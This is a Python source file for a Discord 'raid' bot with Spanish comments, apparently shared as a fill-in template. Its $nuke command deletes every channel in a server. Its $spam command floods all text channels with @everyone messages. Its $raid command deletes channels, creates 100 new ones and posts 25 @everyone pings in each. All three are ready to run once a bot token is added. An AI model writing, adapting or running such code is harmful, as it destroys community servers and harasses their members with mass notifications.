import discord
from discord.ext import commands
import asyncio

intents = discord.Intents.default()
intents.message_content = True
intents.guilds = True
intents.members = True

bot = commands.Bot(command_prefix='$', intents=intents)

@bot.event
async def on_ready():
    print('BOT RAID INICIADO')

@bot.command()
@commands.cooldown(1, 20, commands.BucketType.user)
async def nuke(ctx):
    await ctx.message.delete()
    guild = ctx.guild

    try:
        # Eliminar todos los canales
        delete_tasks = [channel.delete() for channel in guild.channels]
        await asyncio.gather(*delete_tasks, return_exceptions=True)
    except Exception as e:
        print(f"Error al eliminar canales: {e}")

    try:
        # Crear nuevo canal
        new_channel = await guild.create_text_channel('SERVER NUKEADO')

        # Mensaje de línea decorativa opcional
        mensaje = "@everyone\nNuked by YOUR NAME"

        # Contenido embed con glitch text
        contenido = (
    "ㅤㅤㅤ💸     @everyone      "
    "**Nuked by 2zta and Siquej** \n\n"
    "ㅤㅤㅤㅤㅤ **** \n"
    ""
)

        embed = discord.Embed(description=contenido, color=discord.Color.dark_red())
        embed.set_image(url="Image url")
        embed.set_footer(text=f"Nuke ejecutado por {ctx.author.name}")

        await new_channel.send(content=mensaje, embed=embed)

    except Exception as e:
        print(f"Error al crear el canal o enviar el mensaje: {e}")

@nuke.error
async def nuke_error(ctx, error):
    if isinstance(error, commands.CommandOnCooldown):
        await ctx.send(f"⏳ | Comando en cooldown. Prueba en {error.retry_after:.1f} segundos.", delete_after=10)

@bot.command()
@commands.cooldown(1, 20, commands.BucketType.user)
async def spam(ctx):
    await ctx.message.delete()

    mensaje = "@everyone\nLINK YOUR DC "
    contenido = (
    "ㅤㅤㅤ💸     @everyone      "
    "**ꜱᴘᴀᴍ ᴇᴊᴇᴄᴜᴛᴀᴅᴏ ᴘᴏʀ Botraidrokuu** 💸\n\n"
    "ㅤㅤㅤㅤㅤ🤡 **JOIN MY SV BITCH** 🤡\n"
    "ㅤㅤㅤㅤㅤ LINK YOUR DC"
)

    embed = discord.Embed(description=contenido, color=discord.Color.red())
    embed.set_image(url="your image url")

    tasks = []
    for channel in ctx.guild.text_channels:
        for _ in range(10):  # Donde dice el numero 10 es para poner la veces que quieras que haga spam en todos los canales ejemplo 10 veces 
            tasks.append(channel.send(content=mensaje, embed=embed))

    results = await asyncio.gather(*tasks, return_exceptions=True)
    for result in results:
        if isinstance(result, Exception):
            print(f"Error enviando mensaje: {result}")

@spam.error
async def spam_error(ctx, error):
    if isinstance(error, commands.CommandOnCooldown):
        await ctx.send(f"⏳ | Comando en cooldown. Prueba en {error.retry_after:.1f} segundos.", delete_after=10)


@bot.command()
@commands.cooldown(1, 20, commands.BucketType.user)
async def raid(ctx):
    await ctx.message.delete()

    guild = ctx.guild

    delete_tasks = [channel.delete() for channel in guild.channels if channel.type in (discord.ChannelType.text, discord.ChannelType.voice)]
    await asyncio.gather(*delete_tasks, return_exceptions=True)

    channel_name = "Raid by 2zta and Siquej"
    create_tasks = [guild.create_text_channel(channel_name) for _ in range(100)]
    new_channels = await asyncio.gather(*create_tasks, return_exceptions=True)

    # Contenido del mensaje
    mensaje = "@everyone\nYour text "
    contenido = (
    "ㅤㅤㅤ     @everyone      "
    "**your text** \n\n"
    "ㅤㅤㅤㅤㅤ **** \n"
    "ㅤㅤㅤㅤㅤ "
)

    embed = discord.Embed(description=contenido, color=discord.Color.red())
    embed.set_image(url="YOUR LINK IMAGE")

    send_tasks = []
    for channel in new_channels:
        if isinstance(channel, discord.TextChannel):
            for _ in range(25):  
                send_tasks.append(channel.send(content=mensaje, embed=embed))

    await asyncio.gather(*send_tasks, return_exceptions=True)

@raid.error
async def raid_error(ctx, error):
    if isinstance(error, commands.CommandOnCooldown):
        await ctx.send(f"⏳ | Comando en cooldown. Prueba en {error.retry_after:.1f} segundos.", delete_after=10)


bot.run('YOUR TOKEN BOT DC')
